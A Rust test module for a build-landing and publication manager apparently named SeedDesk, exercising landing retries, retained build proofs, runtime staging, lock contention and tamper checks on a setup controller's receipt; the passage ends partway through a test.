use super::*;

#[track_caller]
fn launch_resolution_repo(state_name: &str) -> (TempDir, String, ManagerPaths) {
    let (repository, base_oid) = initialize_repository();
    let paths = resolve_paths(
        Some(repository.path()),
        Some(&repository.path().join(".git").join(state_name)),
        None,
    )
    .unwrap();
    (repository, base_oid, paths)
}

#[track_caller]
fn retain_full_proof(git_common_directory: &Path, release: &Path, oid: &str) {
    drop(retain_canonical_build(git_common_directory, release, oid, &GateScope::Full).unwrap());
}

#[track_caller]
fn retained_canonical_proof(state_name: &str) -> (TempDir, String, ManagerPaths) {
    let (repository, base_oid, paths) = launch_resolution_repo(state_name);
    write_test_complete_release(repository.path());
    retain_full_proof(
        &paths.git_common_directory,
        &repository.path().join("target/release"),
        &base_oid,
    );
    (repository, base_oid, paths)
}

#[track_caller]
fn assert_published_stage_requests(shared: &Shared, oid: &str, record: &Path, message: &str) {
    let (started, finished, _) = publication_events(shared, oid);
    assert!(started && finished, "{message}");
    assert_eq!(
        recorded_stage_requests(record),
        vec![expected_stage_request(&retained_proof_directory(
            shared, oid
        ))]
    );
}

#[test]
fn interrupted_landing_retries_from_durable_publication_intent() {
    let pending_oid = "b".repeat(40);
    let expected_candidate_id = "d".repeat(64);
    let mut state = test_empty_persistent(ManagerPhase::Landing {
        expected_canonical_oid: "a".repeat(40),
        integration_oid: pending_oid.clone(),
    });
    state.integration.pending_publication_oid = Some(pending_oid);
    state.integration.prepared_candidate_id = Some(TEST_CANDIDATE_ID.to_owned());
    state.integration.expected_canonical_candidate_id = Some(expected_candidate_id.clone());
    recover_interrupted_phase(&mut state);
    assert_eq!(state.phase, ManagerPhase::Idle);
    assert!(state.integration.prepared_candidate_id.is_none());
    assert_eq!(
        state.integration.expected_canonical_candidate_id.as_deref(),
        Some(expected_candidate_id.as_str())
    );
}

#[test]
fn unchanged_failed_landing_returns_to_timed_retry() {
    let builder = TestManagerFixture::builder();
    let base_oid = builder.base_oid.clone();
    let integration_oid = "b".repeat(40);
    let fixture = builder
        .git_state("landing-retry-state")
        .validation_dir()
        .in_landing(&base_oid, &integration_oid)
        .build();

    assert!(matches!(
        handle_failed_landing(
            &fixture.shared,
            &fixture.base_oid,
            &integration_oid,
            &failed_git_output("index.lock is busy"),
        )
        .unwrap(),
        LandingProgress::Halted
    ));

    let state = fixture.state();
    assert!(state
        .persistent
        .integration
        .pending_publication_oid
        .is_none());
    assert_eq!(
        state.persistent.phase,
        ManagerPhase::ReadyToLand { integration_oid }
    );
    assert!(phase_waits_for_timer_or_user(&state.persistent.phase));
}

#[test]
fn failed_landing_rechecks_source_before_clearing_write_ahead_intent() {
    let builder = TestManagerFixture::builder();
    let base_oid = builder.base_oid.clone();
    let integration_oid = builder.commit_and_reset(
        "crates/seeddesk-desktop/src/main.rs",
        "fn main() { println!(\"landed during failed-result inspection\"); }\n",
        "race failed landing settlement",
    );
    let fixture = builder
        .git_state("landing-recheck-state")
        .validation_dir()
        .in_landing(&base_oid, &integration_oid)
        .integration_oid(Some(integration_oid.clone()))
        .build();

    handle_failed_landing_with_hook(
        &fixture.shared,
        &fixture.base_oid,
        &integration_oid,
        &failed_git_output("ambiguous merge result"),
        || {
            git_success(
                fixture.repo(),
                ["reset", "--hard", &integration_oid],
                "land source after the first failed-result observation",
            )?;
            Ok(())
        },
    )
    .unwrap();

    let state = fixture.state();
    assert_eq!(
        state.persistent.pending_landing,
        Some(test_pending_landing(&fixture.base_oid, &integration_oid))
    );
    assert!(matches!(
        &state.persistent.phase,
        ManagerPhase::WaitingForRetryableOperation {
            operation: RetryableOperationKind::InspectCanonical,
            oid,
            ..
        } if oid == &integration_oid
    ));
    drop(state);
    assert_eq!(fixture.head(), integration_oid);
}

#[test]
fn failed_landing_rejects_changed_endpoint_intent() {
    let builder = TestManagerFixture::builder();
    let base_oid = builder.base_oid.clone();
    let intended_oid = "b".repeat(40);
    let requested_oid = "c".repeat(40);
    let landing = PendingLanding {
        expected_candidate_id: "d".repeat(64),
        observed_build_oid: base_oid.clone(),
        ..test_pending_landing(&base_oid, &intended_oid)
    };
    let fixture = builder
        .git_state("landing-invariant-state")
        .phase(ManagerPhase::Landing {
            expected_canonical_oid: base_oid.clone(),
            integration_oid: requested_oid.clone(),
        })
        .pending_landing(landing.clone())
        .build();

    let error = match handle_failed_landing(
        &fixture.shared,
        &fixture.base_oid,
        &requested_oid,
        &failed_git_output("synthetic invariant mismatch"),
    ) {
        Err(error) => error,
        Ok(_) => panic!("changed landing endpoints were accepted"),
    };
    assert!(format!("{error:#}").contains("landing identity changed"));
    assert_eq!(fixture.state().persistent.pending_landing, Some(landing));
}

#[test]
fn changed_head_after_failed_landing_preserves_the_safety_block() {
    let builder = TestManagerFixture::builder();
    let base_oid = builder.base_oid.clone();
    let integration_oid = "b".repeat(40);
    let fixture = builder
        .git_state("landing-block-state")
        .in_landing(&base_oid, &integration_oid)
        .build();
    let changed_oid = fixture.commit(
        "manual-change",
        "changed concurrently\n",
        "concurrent canonical change",
    );

    assert!(matches!(
        handle_failed_landing(
            &fixture.shared,
            &fixture.base_oid,
            &integration_oid,
            &failed_git_output("cannot lock ref"),
        )
        .unwrap(),
        LandingProgress::Halted
    ));
    let state = fixture.state();
    assert!(matches!(
        state.persistent.phase,
        ManagerPhase::Blocked { .. }
    ));
    assert!(state.persistent.pending_landing.is_some());
    assert_eq!(fixture.head(), changed_oid);
}

#[test]
fn exact_landed_head_after_failed_merge_finishes_source_landing() {
    let builder = TestManagerFixture::builder();
    let base_oid = builder.base_oid.clone();
    let integration_oid = builder.commit(
        "crates/seeddesk-desktop/src/main.rs",
        "fn main() { println!(\"landed despite status\"); }\n",
        "landed integration",
    );
    let fixture = builder
        .git_state("landing-publish-state")
        .scratch_at(&integration_oid)
        .in_landing(&base_oid, &integration_oid)
        .integration_oid(Some(integration_oid.clone()))
        .validated_oid(&integration_oid)
        .build();

    assert!(matches!(
        handle_failed_landing(
            &fixture.shared,
            &fixture.base_oid,
            &integration_oid,
            &failed_git_output("ambiguous Git exit"),
        )
        .unwrap(),
        LandingProgress::Progressed
    ));
    let state = fixture.state();
    assert_eq!(state.persistent.phase, ManagerPhase::Idle);
    assert!(state.persistent.pending_landing.is_none());
    assert!(state
        .persistent
        .integration
        .pending_publication_oid
        .is_none());
}

/// Canonical sits at its base and scratch at the validated integration commit with a complete
/// release beside it. Its controller answers `stage` per `staging` and records every request in the
/// returned file.
#[track_caller]
fn validated_stable_landing(
    state_name: &str,
    staging: FakeStaging,
) -> (TestManagerFixture, String, PathBuf) {
    let builder = TestManagerFixture::builder();
    let integration_oid = builder.commit_and_reset(
        "src/compositor.rs",
        "// validated stable source\n",
        "validated stable source",
    );
    let record = builder.repo().join(".git/stage-requests.log");
    let fixture = builder
        .git_state(state_name)
        .validation_dir()
        .validated_at(&integration_oid)
        .with_proposal(|repo, base_oid| {
            test_stable_proposal(
                "source-only-landing",
                repo,
                base_oid,
                &integration_oid,
                ProposalStatus::Integrated {
                    integration_oid: integration_oid.clone(),
                },
            )
        })
        .build_with(|paths, _| {
            write_test_complete_release(&paths.scratch_worktree);
            install_recording_controller(
                &paths.scratch_worktree.join("target/release"),
                &record,
                staging,
            );
        });
    (fixture, integration_oid, record)
}

#[test]
fn validated_stable_source_lands_and_publishes_its_runtime_for_super_w() {
    let (fixture, integration_oid, record) =
        validated_stable_landing("source-only-landing-state", FakeStaging::Staged);
    assert!(reconcile_once(&fixture.shared).unwrap());

    assert_eq!(fixture.head(), integration_oid);
    assert!(
        CanonicalBuildProof::open(&fixture.paths().git_common_directory, &integration_oid)
            .unwrap()
            .is_some(),
        "a validated non-app landing retains the complete gate output for new chats"
    );
    {
        let state = fixture.state();
        assert!(state.persistent.pending_landing.is_none());
        assert!(state
            .persistent
            .integration
            .pending_publication_oid
            .is_none());
        assert!(matches!(
            state.persistent.proposals[0].status,
            ProposalStatus::Landed { .. }
        ));
        assert_eq!(state.persistent.phase, ManagerPhase::Idle);
    }
    // Super+W activates whatever was staged last, so landing stages from the retained proof and its
    // retained controller—matching canonical `make check`—never the mutable scratch worktree.
    assert_published_stage_requests(
        &fixture.shared,
        &integration_oid,
        &record,
        "the landing publishes the retained runtime for Super+W",
    );
}

/// The landing manager can be older than the commit it lands; its own build's executable list says
/// nothing about the runtime the commit's gate composed, so removing an executable still lands and
/// publishes for Super+W.
#[test]
fn a_landing_may_remove_an_executable_this_managers_build_still_has() {
    let (fixture, integration_oid, record) =
        validated_stable_landing("removed-executable-state", FakeStaging::Staged);
    let removed = "seeddesk-recorder";
    assert!(
        seeddesk_core::canonical_build::REQUIRED_CANONICAL_BUILD_OUTPUTS.contains(&removed),
        "this manager's own build must still have what the landing removes"
    );
    fs::remove_file(fixture.scratch().join("target/release").join(removed)).unwrap();

    assert!(reconcile_once(&fixture.shared).unwrap());

    assert_eq!(fixture.head(), integration_oid);
    let (started, finished, diagnostics) = publication_events(&fixture.shared, &integration_oid);
    assert!(started && finished, "{diagnostics:?}");
    assert!(
        !diagnostics
            .iter()
            .any(|message| message.contains("will rebuild and retest")),
        "{diagnostics:?}"
    );
    let requests = recorded_stage_requests(&record);
    assert_eq!(requests.len(), 1);
    assert!(
        !requests[0]
            .iter()
            .any(|argument| argument.contains(removed)),
        "{:?}",
        requests[0]
    );
}

#[test]
fn a_refused_canonical_generation_never_reopens_the_landing() {
    let (fixture, integration_oid, record) =
        validated_stable_landing("refused-publication-state", FakeStaging::Refused);
    assert!(reconcile_once(&fixture.shared).unwrap());

    assert_eq!(fixture.head(), integration_oid);
    {
        let state = fixture.state();
        assert!(state.persistent.pending_landing.is_none());
        assert!(matches!(
            state.persistent.proposals[0].status,
            ProposalStatus::Landed { .. }
        ));
        assert_eq!(state.persistent.phase, ManagerPhase::Idle);
    }
    let (started, finished, diagnostics) = publication_events(&fixture.shared, &integration_oid);
    assert!(started && !finished);
    assert!(
        diagnostics.iter().any(|message| {
            message.contains("Super+W keeps activating the previously staged generation")
                && message.contains("refused")
        }),
        "{diagnostics:?}"
    );
    // A refusal of the bytes themselves is deterministic, so it is asked
    // exactly once, and nothing in the reconcile loop asks again: the landing
    // is settled, and only the next landing or a canonical build publishes.
    assert_eq!(recorded_stage_requests(&record).len(), 1);
    let _ = reconcile_once(&fixture.shared);
    assert_eq!(recorded_stage_requests(&record).len(), 1);
}

#[test]
fn a_briefly_held_launch_lock_is_retried_before_the_landing_gives_up() {
    // The refusal names no lock this manager could wait on, so it is asked
    // again on the manager's cadence rather than waited out.
    let (fixture, integration_oid, record) = validated_stable_landing(
        "contended-publication-state",
        FakeStaging::StagedFromAttempt(3),
    );
    assert!(reconcile_once(&fixture.shared).unwrap());

    let (started, finished, _) = publication_events(&fixture.shared, &integration_oid);
    assert!(started && finished);
    let requests = recorded_stage_requests(&record);
    assert_eq!(requests.len(), 3);
    let expected =
        expected_stage_request(&retained_proof_directory(&fixture.shared, &integration_oid));
    assert!(requests.iter().all(|request| request == &expected));
    assert!(matches!(
        fixture.state().persistent.proposals[0].status,
        ProposalStatus::Landed { .. }
    ));
}

#[test]
fn a_launch_lock_held_past_every_attempt_is_waited_for_rather_than_given_up() {
    let (fixture, integration_oid, record) =
        validated_stable_landing("held-launch-lock-publication-state", FakeStaging::Staged);
    let lock = fixture.paths().launch_operation_lock_path.clone();
    let preview = acquire_exclusive_lock(&lock, CrossProcessLockPurpose::PreviewGenerationPublish);
    install_recording_controller(
        &fixture.scratch().join("target/release"),
        &record,
        FakeStaging::RefusedWhileLocked(lock),
    );

    // The preview ends only once the landing is waiting for it. Asking again
    // on a cadence instead spends every attempt while it still holds the
    // lock, and the landing gives the publication up before that.
    let awaited = LAUNCH_OPERATION_AWAITED.subscribe().unwrap();
    let shared = Arc::new(fixture.shared);
    let landing = {
        let shared = Arc::clone(&shared);
        seeddesk_wait::spawn(thread::Builder::new(), move || {
            reconcile_once(&shared).map_err(|error| format!("{error:#}"))
        })
        .unwrap()
    };
    let deadline = seeddesk_test_seal::hang_guard::deadline(Duration::from_secs(60));
    let first = seeddesk_wait::first_ready(
        &[
            (awaited.as_fd(), seeddesk_wait::Interest::Readable),
            (landing.as_fd(), seeddesk_wait::Interest::Readable),
        ],
        &|| seeddesk_test_seal::hang_guard::remaining(deadline),
    )
    .unwrap();
    assert_eq!(
        first,
        Some(0),
        "the landing never waited for the launch-operation lock a preview held: {:?}",
        publication_events(&shared, &integration_oid).2
    );
    drop(preview);
    assert!(landing.join().unwrap().unwrap());

    let (started, finished, diagnostics) = publication_events(&shared, &integration_oid);
    assert!(started && finished, "{diagnostics:?}");
    assert_eq!(
        recorded_stage_requests(&record).len(),
        2,
        "refused once while the preview held the lock, staged once it let go"
    );
}

#[test]
fn markdown_only_landing_reuses_the_base_runtime_and_its_build_identity() {
    let builder = TestManagerFixture::builder();
    let base_oid = builder.base_oid.clone();
    write_test_complete_release(builder.repo());
    let record = builder.repo().join(".git/stage-requests.log");
    install_recording_controller(
        &builder.repo().join("target/release"),
        &record,
        FakeStaging::Staged,
    );
    let integration_oid = builder.commit_and_reset(
        "docs/ONLY.md",
        "accepted documentation\n",
        "documentation only",
    );
    let fixture = builder
        .git_state("documentation-landing-state")
        .validation_dir()
        .validated_at(&integration_oid)
        .with_proposal(|repo, base_oid| {
            test_documentation_proposal(
                "documentation-landing",
                repo,
                base_oid,
                &integration_oid,
                ProposalStatus::Integrated {
                    integration_oid: integration_oid.clone(),
                },
            )
        })
        .build_with(|paths, persistent| {
            retain_full_proof(
                &paths.git_common_directory,
                &persistent.repository_root.join("target/release"),
                &base_oid,
            );
        });

    assert!(reconcile_once(&fixture.shared).unwrap());
    assert_eq!(fixture.head(), integration_oid);
    let proof = CanonicalBuildProof::open(&fixture.paths().git_common_directory, &integration_oid)
        .unwrap()
        .expect("the documentation landing carries its base runtime forward");
    assert_eq!(proof.head_oid(), integration_oid);
    assert_eq!(proof.runtime_head_oid(), fixture.base_oid);
    drop(proof);
    // The documentation landing stages the unchanged runtime again, from its
    // own proof, so Super+W follows the accepted source commit even though no
    // byte moved.
    assert_published_stage_requests(
        &fixture.shared,
        &integration_oid,
        &record,
        "documentation landing publishes its retained runtime",
    );

    let launch =
        launchable_retained_canonical_build(fixture.paths(), &integration_oid, &fixture.base_oid)
            .unwrap();
    assert_eq!(launch.runtime_head_oid(), fixture.base_oid);
    let error =
        launchable_retained_canonical_build(fixture.paths(), &integration_oid, &integration_oid)
            .unwrap_err();
    assert!(format!("{error:#}").contains("not retained runtime revision"));
}

/// Canonical sits at its base (single-build runtime) and scratch at the validated app-only commit
/// with the release directory left as the base's gate left it. The caller writes what this
/// landing's own gate handed over.
#[track_caller]
fn validated_app_only_landing(state_name: &str) -> (TestManagerFixture, String, PathBuf) {
    let builder = TestManagerFixture::builder();
    let base_oid = builder.base_oid.clone();
    let integration_oid = builder.commit_and_reset(
        "apps/example/src/main.rs",
        "fn main() {}\n",
        "validated application",
    );
    let record = builder.repo().join(".git/stage-requests.log");
    let fixture = builder
        .git_state(state_name)
        .validation_dir()
        .validated_at(&integration_oid)
        .with_proposal(|repo, base_oid| {
            test_integrated_proposal(
                "app-only-landing",
                repo,
                base_oid,
                &integration_oid,
                &integration_oid,
            )
        })
        .build_with(|paths, _| {
            write_test_complete_release(&paths.scratch_worktree);
            let release = paths.scratch_worktree.join("target/release");
            install_recording_controller(&release, &record, FakeStaging::Staged);
            write_stamped_release_executable(&release.join("seeddesk-app-example"), &base_oid);
            stamp_release(&release, &base_oid);
        });
    retain_full_proof(
        &fixture.paths().git_common_directory,
        &fixture.scratch().join("target/release"),
        &fixture.base_oid,
    );
    (fixture, integration_oid, record)
}

#[track_caller]
fn write_stamped_release_executable(path: &Path, identity: &str) {
    write_executable_script(
        path,
        seeddesk_core::build_identity::stamped_executable_image(identity),
        0o700,
    );
}

#[track_caller]
fn write_setup_controller(root: &Path, identity: &str) -> serde_json::Value {
    let directory = root.join("target/maintenance-controller");
    fs::create_dir_all(&directory).unwrap();
    let binary = directory.join("seeddeskctl");
    write_stamped_release_executable(&binary, identity);
    let receipt = serde_json::json!({
        "schema": 1, "build_id": identity,
        "arguments": ["build", "--release", "--locked", "--no-default-features", "--bin", "seeddeskctl"],
        "sha256": seeddesk_core::digest::hex(Sha256::digest(fs::read(binary).unwrap())),
    });
    seeddesk_atomic_file::write(
        directory.join("build-v1.json"),
        serde_json::to_vec(&receipt).unwrap(),
    )
    .unwrap();
    receipt
}

#[test]
fn landing_keeps_the_prepared_setup_controller_and_python_selects_it_without_cargo() {
    let (fixture, oid, _record) =
        validated_stable_landing("setup-controller-state", FakeStaging::Staged);
    write_setup_controller(fixture.scratch(), &oid);
    assert!(reconcile_once(&fixture.shared).unwrap());
    let kept = fixture
        .repo()
        .join("target/maintenance-controller/seeddeskctl");
    assert_eq!(fs::metadata(&kept).unwrap().mode() & 0o777, 0o555);
    assert_ne!(
        fs::metadata(&kept).unwrap().ino(),
        fs::metadata(
            fixture
                .scratch()
                .join("target/maintenance-controller/seeddeskctl")
        )
        .unwrap()
        .ino()
    );
    // Exercise the real Python receipt reader after the real landing copy.
    // This fixture has no Cargo wrapper: a miss cannot silently compile.
    let output = Command::new("/usr/bin/python3")
        .args(["-I", "-B", "-c", "import sys; from pathlib import Path; sys.path.insert(0, sys.argv[1]); import maintenance_controller as m; print(m.controller_for_setup(Path(sys.argv[2])))"])
        .arg(repository_root().join("scripts"))
        .arg(fixture.repo())
        .output().unwrap();
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    assert_eq!(
        String::from_utf8_lossy(&output.stderr),
        "Taking the setup controller from the matching clean build.\n"
    );
    assert_eq!(
        String::from_utf8_lossy(&output.stdout).trim(),
        kept.to_str().unwrap()
    );
}

#[test]
fn landing_refuses_another_setup_commit_recipe_digest_or_stamp() {
    for changed in ["commit", "recipe", "digest", "stamp", "symlink", "missing"] {
        let source = TempDir::new().unwrap();
        let canonical = TempDir::new().unwrap();
        let oid = "a".repeat(40);
        let mut receipt = write_setup_controller(source.path(), &oid);
        let directory = source.path().join("target/maintenance-controller");
        match changed {
            "commit" => receipt["build_id"] = serde_json::json!("b".repeat(40)),
            "recipe" => receipt["arguments"] = serde_json::json!(["build", "--release"]),
            "digest" => receipt["sha256"] = serde_json::json!("0".repeat(64)),
            "stamp" => {
                write_stamped_release_executable(&directory.join("seeddeskctl"), &"b".repeat(40));
                receipt["sha256"] = serde_json::json!(seeddesk_core::digest::hex(Sha256::digest(
                    fs::read(directory.join("seeddeskctl")).unwrap()
                )));
            }
            "symlink" => {
                fs::rename(directory.join("seeddeskctl"), directory.join("alias")).unwrap();
                std::os::unix::fs::symlink("alias", directory.join("seeddeskctl")).unwrap();
            }
            "missing" => fs::remove_file(directory.join("seeddeskctl")).unwrap(),
            _ => unreachable!(),
        }
        seeddesk_atomic_file::write(
            directory.join("build-v1.json"),
            serde_json::to_vec(&receipt).unwrap(),
        )
        .unwrap();
        assert!(
            retain_setup_controller(source.path(), canonical.path(), &oid).is_err(),
            "{changed}"
        );
        assert!(!canonical
            .path()
            .join("target/maintenance-controller/build-v1.json")
            .exists());
    }
}

#[test]
fn a_documentation_gate_prepares_setup_before_landing_and_keeps_the_compile_fallback() {
    for preparation_succeeds in [true, false] {
        let mut builder = TestManagerFixture::builder();
        let script = format!(
            "import sys\nfrom pathlib import Path\nassert sys.argv[1:] == ['--root', '.', 'prepare']\nassert Path('target/gate-completed').is_file()\nprint('prepared-after-gate', flush=True)\nsys.exit({})\n",
            if preparation_succeeds { 0 } else { 1 }
        );
        let base = builder.advance_base(
            "scripts/maintenance_controller.py",
            &script,
            "setup recipe fixture",
        );
        let oid =
            builder.commit_and_reset("docs/ONLY.md", "documentation\n", "documentation landing");
        let mut fixture = builder
            .validation_dir()
            .scratch_at(&oid)
            .integration_oid(Some(oid.clone()))
            .with_proposal(|repo, base_oid| {
                test_documentation_proposal(
                    "documentation",
                    repo,
                    base_oid,
                    &oid,
                    ProposalStatus::Integrated {
                        integration_oid: oid.clone(),
                    },
                )
            })
            .build();
        // The fixture gate and prerequisite do no compilation or validation;
        // the real stage coordinator still invokes the preparation recipe.
        fixture.shared.validation_command.unsandboxed = true;
        fixture.shared.validation_command.program = PathBuf::from("/usr/bin/python3");
        fixture.shared.validation_command.arguments = vec!["-c".into(), "from pathlib import Path; Path('target').mkdir(exist_ok=True); Path('target/gate-completed').touch()".into()];
        validate_if_needed(&fixture.shared).unwrap();
        let state = fixture.state();
        assert_eq!(
            state.persistent.integration.validated_oid.as_deref(),
            Some(oid.as_str())
        );
        let log = fixture
            .paths()
            .validation_directory
            .join(format!("{oid}-1-setup-controller.log"));
        assert!(fs::read_to_string(log)
            .unwrap()
            .contains("prepared-after-gate"));
        assert_eq!(
            has_diagnostic_matching(&state, &["explicit sudo setup retains its build fallback"]),
            !preparation_succeeds
        );
        assert_eq!(
            fixture.head(),
            base,
            "preparation finishes before the canonical fast-forward"
        );
    }
}

/// Stamp `identity` into every executable in `release` that a build stamps, matching a gate's
/// full-runtime hand-over: all except the controller (replaced by the recording stub) and the X
/// server (never stamped).
#[track_caller]
fn stamp_release(release: &Path, identity: &str) {
    for entry in fs::read_dir(release).unwrap() {
        let entry = entry.unwrap();
        let name = entry.file_name();
        let metadata = entry.metadata().unwrap();
        if name == "seeddeskctl"
            || name == "Xwayland"
            || name == "sdscheduler"
            || !metadata.is_file()
            || metadata.permissions().mode() & 0o111 == 0
        {
            continue;
        }
        write_stamped_release_executable(&entry.path(), identity);
    }
}

#[track_caller]
fn carried_identity(path: &Path) -> Option<String> {
    seeddesk_core::build_identity::stamped_build_id_of(&fs::File::open(path).unwrap()).unwrap()
}

/// App-only landings keep the full single-identity runtime from their gate for `sudo make run-fast`
/// and Restart SeedDesk; mixing an older runtime with the new app leaves broker/controller/manager
/// mismatching the receipt and causes launch refusal.
#[test]
fn app_only_landing_keeps_one_build_that_a_launch_installs() {
    let (fixture, integration_oid, record) = validated_app_only_landing("app-only-proof-state");
    // The gate of this landing hands over the whole runtime under the
    // landed commit: its unchanged components taken from the runtime
    // component store and stamped, the changed application built.
    let release = fixture.scratch().join("target/release");
    stamp_release(&release, &integration_oid);

    assert!(reconcile_once(&fixture.shared).unwrap());
    assert_eq!(fixture.head(), integration_oid);
    let proof = CanonicalBuildProof::open(&fixture.paths().git_common_directory, &integration_oid)
        .unwrap()
        .expect("the app-only landing keeps the runtime its gate handed over");
    assert_eq!(
        proof.gated_scope(),
        Some(&GateScope::apps(["example".to_owned()]).unwrap())
    );
    assert_eq!(proof.runtime_head_oid(), integration_oid);
    let artifacts = proof
        .artifact_paths()
        .unwrap()
        .into_iter()
        .collect::<std::collections::BTreeMap<_, _>>();
    for (name, path) in &artifacts {
        if let Some(carried) = carried_identity(path) {
            assert_eq!(carried, integration_oid, "{name:?}");
        }
    }
    for name in [
        "seeddesk",
        "seeddesk-desktop",
        "seeddesk-merge-manager",
        "seeddesk-mutator",
        "seeddesk-app-catalog",
        "seeddesk-app-example",
    ] {
        assert_eq!(
            carried_identity(&artifacts[OsStr::new(name)]).as_deref(),
            Some(integration_oid.as_str()),
            "{name}"
        );
    }
    // run-fast asks the kept merge manager itself, whose own identity must be
    // the receipt's runtime revision.
    let resolver = carried_identity(&artifacts[OsStr::new("seeddesk-merge-manager")]).unwrap();
    drop(proof);
    let launch =
        launchable_retained_canonical_build(fixture.paths(), &integration_oid, &resolver).unwrap();
    assert_eq!(launch.runtime_head_oid(), integration_oid);
    drop(launch);
    assert!(
        CanonicalBuildProof::open(&fixture.paths().git_common_directory, &fixture.base_oid)
            .unwrap()
            .is_none(),
        "the landing prunes the runtime it superseded"
    );
    let (started, finished, _) = publication_events(&fixture.shared, &integration_oid);
    assert!(started && finished);
    let proof_directory = retained_proof_directory(&fixture.shared, &integration_oid);
    let requests = recorded_stage_requests(&record);
    assert_eq!(requests.len(), 1);
    assert_eq!(
        requests[0][..5],
        [
            "stage".to_owned(),
            "--desktop".to_owned(),
            proof_directory
                .join("seeddesk-desktop")
                .display()
                .to_string(),
            "--renderer".to_owned(),
            proof_directory
                .join("seeddesk-renderer")
                .display()
                .to_string(),
        ]
    );
    for artifact in ["app-catalog", "app-example", "merge-manager", "mutator"] {
        let specification = format!(
            "{artifact}={}",
            proof_directory
                .join(format!("seeddesk-{artifact}"))
                .display()
        );
        assert!(
            requests[0].contains(&specification),
            "{specification} is missing from {:?}",
            requests[0]
        );
    }
}

/// An older manager's app-only landing handed over only the changed app beside previous-gate root
/// executables carrying another build. Seeing mixed builds, landing drops the validation, leaves
/// the commit unlanded, and re-gates to hand over a whole runtime.
#[test]
fn an_app_only_landing_whose_release_names_two_builds_is_gated_again() {
    let (fixture, integration_oid, record) =
        validated_app_only_landing("app-only-stale-release-state");
    let release = fixture.scratch().join("target/release");
    write_stamped_release_executable(&release.join("seeddesk-app-example"), &integration_oid);

    assert!(reconcile_once(&fixture.shared).unwrap());
    assert_eq!(fixture.head(), fixture.base_oid);
    assert!(
        CanonicalBuildProof::open(&fixture.paths().git_common_directory, &integration_oid)
            .unwrap()
            .is_none()
    );
    let state = fixture.state();
    assert_eq!(state.persistent.integration.validated_oid, None);
    let expected_mismatch = format!(
        "carries build identity {}, not {integration_oid}",
        fixture.base_oid
    );
    assert!(
        has_diagnostic_matching(&state, &[&expected_mismatch, "will rebuild and retest"]),
        "the refusal says which build the release output named"
    );
    drop(state);
    assert!(recorded_stage_requests(&record).is_empty());
}

#[test]
fn a_clean_canonical_head_with_a_retained_proof_resolves_for_launch() {
    let (_repository, base_oid, paths) = retained_canonical_proof("resolve-launch-state");
    let proof = launchable_retained_canonical_build(&paths, &base_oid, &base_oid).unwrap();
    assert_eq!(proof.head_oid(), base_oid);
}

#[test]
fn a_dirty_canonical_checkout_never_resolves_a_retained_build() {
    let (repository, base_oid, paths) = retained_canonical_proof("resolve-dirty-state");
    seeddesk_atomic_file::write(repository.path().join("src/lib.rs"), "pub mod changed;\n")
        .unwrap();

    let error = launchable_retained_canonical_build(&paths, &base_oid, &base_oid).unwrap_err();
    assert!(format!("{error:#}").contains("uncommitted changes"));
}

#[test]
fn a_stale_resolving_binary_never_blesses_a_retained_build() {
    let (_repository, base_oid, paths) = retained_canonical_proof("resolve-stale-state");
    let stale = "f".repeat(40);
    let error = launchable_retained_canonical_build(&paths, &base_oid, &stale).unwrap_err();
    assert!(format!("{error:#}").contains("the resolving merge-manager binary was built as"));
}

#[test]
fn a_missing_retained_proof_is_ordinary_absence_for_a_launch() {
    let (_repository, base_oid, paths) = launch_resolution_repo("resolve-absent-state");

    let error = launchable_retained_canonical_build(&paths, &base_oid, &base_oid).unwrap_err();
    assert!(format!("{error:#}").contains("no complete build is kept"));
}

/// A launch installs the complete runtime for its exact commit. Whether a gate
/// judged those bytes decides what the launch says about them, never whether
/// it may install them.
#[test]
fn a_build_no_gate_accepted_resolves_for_a_launch_and_says_which_kind_it_is() {
    let (repository, base_oid, paths) = launch_resolution_repo("resolve-ungated-state");
    write_test_complete_release(repository.path());
    drop(
        seeddesk_core::canonical_build::retain_ungated_canonical_build(
            &paths.git_common_directory,
            &repository.path().join("target/release"),
            &base_oid,
        )
        .unwrap(),
    );

    let proof = launchable_retained_canonical_build(&paths, &base_oid, &base_oid).unwrap();
    assert_eq!(proof.head_oid(), base_oid);
    assert!(
        !proof.acceptance().is_gated(),
        "the launch has to be able to say that no gate accepted these bytes"
    );
}

/// A landing's own acceptance replaces whatever `run-fast` or a restart built
/// for the same commit, and its runtime is what `Super+W` then activates.
#[test]
fn a_landing_replaces_a_build_no_gate_accepted_for_the_same_commit() {
    let fixture = TestManagerFixture::builder()
        .git_state("replace-ungated-state")
        .build_with(|_, persistent| {
            persistent.integration.scratch_worktree = persistent
                .repository_root
                .join(".git/replace-ungated-worktree");
        });
    write_test_complete_release(fixture.repo());
    let release = fixture.repo().join("target/release");
    seeddesk_atomic_file::write(release.join("seeddesk-desktop"), "built without a gate").unwrap();
    drop(
        seeddesk_core::canonical_build::retain_ungated_canonical_build(
            &fixture.paths().git_common_directory,
            &release,
            &fixture.base_oid,
        )
        .unwrap(),
    );
    assert!(
        publish_landed_canonical_generation(&fixture.shared, &fixture.base_oid).unwrap()
            == CanonicalGenerationPublication::NoRetainedRuntime,
        "Super+W must never be given a runtime no gate accepted"
    );

    seeddesk_atomic_file::write(release.join("seeddesk-desktop"), "accepted by the gate").unwrap();
    let accepted = retain_canonical_build(
        &fixture.paths().git_common_directory,
        &release,
        &fixture.base_oid,
        &GateScope::Full,
    )
    .unwrap();
    assert_eq!(accepted.gated_scope(), Some(&GateScope::Full));
    assert_eq!(
        fs::read_to_string(
            accepted
                .artifact_paths()
                .unwrap()
                .into_iter()
                .find(|(name, _)| name == "seeddesk-desktop")
                .unwrap()
                .1
        )
        .unwrap(),
        "accepted by the gate"
    );
}

#[test]
fn a_moved_canonical_head_never_resolves_the_previous_retained_build() {
    let (repository, base_oid, paths) = retained_canonical_proof("resolve-moved-state");
    let moved_oid = commit_path(
        repository.path(),
        "crates/seeddesk-desktop/src/main.rs",
        "fn main() { println!(\"moved past the retained build\"); }\n",
        "moved past the retained build",
    );
    assert_ne!(moved_oid, base_oid);

    let error = launchable_retained_canonical_build(&paths, &base_oid, &base_oid).unwrap_err();
    assert!(format!("{error:#}").contains("not expected commit"));
}

#[test]
fn interrupted_source_landing_completes_from_the_exact_git_endpoint() {
    let builder = TestManagerFixture::builder();
    let base_oid = builder.base_oid.clone();
    let integration_oid = builder.commit(
        "crates/seeddesk-desktop/src/main.rs",
        "fn main() { println!(\"landed before restart\"); }\n",
        "landed before restart",
    );
    let record = builder.repo().join(".git/stage-requests.log");
    let fixture = builder
        .git_state("source-landing-recovery-state")
        .validation_dir()
